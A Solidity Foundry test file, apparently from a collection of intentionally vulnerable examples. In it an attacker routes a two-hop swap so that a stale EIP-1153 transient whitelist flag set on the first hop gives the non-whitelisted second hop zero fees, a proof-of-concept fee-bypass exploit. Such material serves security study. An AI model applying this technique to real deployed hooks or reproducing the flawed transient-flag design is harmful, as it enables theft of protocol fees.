// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import { Test } from "forge-std/Test.sol";
import { PoolManager, IUnlockCallback } from "../../src/01-eip1153-tstore-hook-persistence/PoolManager.sol";
import { VulnerableDiscountHook } from "../../src/01-eip1153-tstore-hook-persistence/VulnerableDiscountHook.sol";
import { PoolKey, SwapParams } from "../../src/01-eip1153-tstore-hook-persistence/Types.sol";

contract HopSwapper {
    PoolManager public immutable manager;

    constructor(PoolManager manager_) {
        manager = manager_;
    }

    function swap(PoolKey calldata key, SwapParams calldata params) external {
        manager.swap(key, params);
    }
}

contract VulnerableRouter is IUnlockCallback {
    PoolManager public immutable manager;
    HopSwapper public immutable hopSwapper;

    constructor(PoolManager manager_) {
        manager = manager_;
        hopSwapper = new HopSwapper(manager_);
    }

    function execute(bytes calldata data) external returns (bytes memory) {
        return manager.unlock(data);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (
            PoolKey memory firstKey,
            SwapParams memory firstParams,
            PoolKey memory secondKey,
            SwapParams memory secondParams
        ) = abi.decode(data, (PoolKey, SwapParams, PoolKey, SwapParams));
        hopSwapper.swap(firstKey, firstParams);
        manager.swap(secondKey, secondParams);
        return "";
    }
}

contract VulnerableDiscountHookTest is Test {
    PoolManager manager;
    VulnerableDiscountHook hook;
    VulnerableRouter router;

    address whitelisted = makeAddr("whitelisted");
    address attacker = makeAddr("attacker");

    PoolKey keyA;
    PoolKey keyB;

    function setUp() public {
        manager = new PoolManager();
        hook = new VulnerableDiscountHook();
        router = new VulnerableRouter(manager);
        hook.setWhitelist(whitelisted, true);
        hook.setWhitelist(address(router.hopSwapper()), true);

        keyA = PoolKey({
            currency0: makeAddr("token0A"),
            currency1: makeAddr("token1A"),
            fee: 3000,
            tickSpacing: 60,
            hooks: address(hook)
        });
        keyB = PoolKey({
            currency0: makeAddr("token0B"),
            currency1: makeAddr("token1B"),
            fee: 3000,
            tickSpacing: 60,
            hooks: address(hook)
        });
    }

    function test_staleTransientDiscountBleedsIntoSecondHop_sameUnlock() public {
        SwapParams memory params = SwapParams({ zeroForOne: true, amountSpecified: 1_000_000, sqrtPriceLimitX96: 0 });

        vm.prank(attacker);
        router.execute(abi.encode(keyA, params, keyB, params));

        assertEq(
            manager.lastSwapFeeBps(), 0, "second hop is not whitelisted but still pays zero from stale transient flag"
        );
        assertEq(manager.totalFeesCollected(), 0, "second hop should have paid fees without cross-hop bleed");
    }

    function test_whitelistedFirstHop_setsExpectedZeroFee() public {
        SwapParams memory params = SwapParams({ zeroForOne: true, amountSpecified: 1_000_000, sqrtPriceLimitX96: 0 });

        vm.prank(whitelisted);
        router.execute(abi.encode(keyA, params, keyA, params));

        assertEq(manager.lastSwapFeeBps(), 0);
    }
}
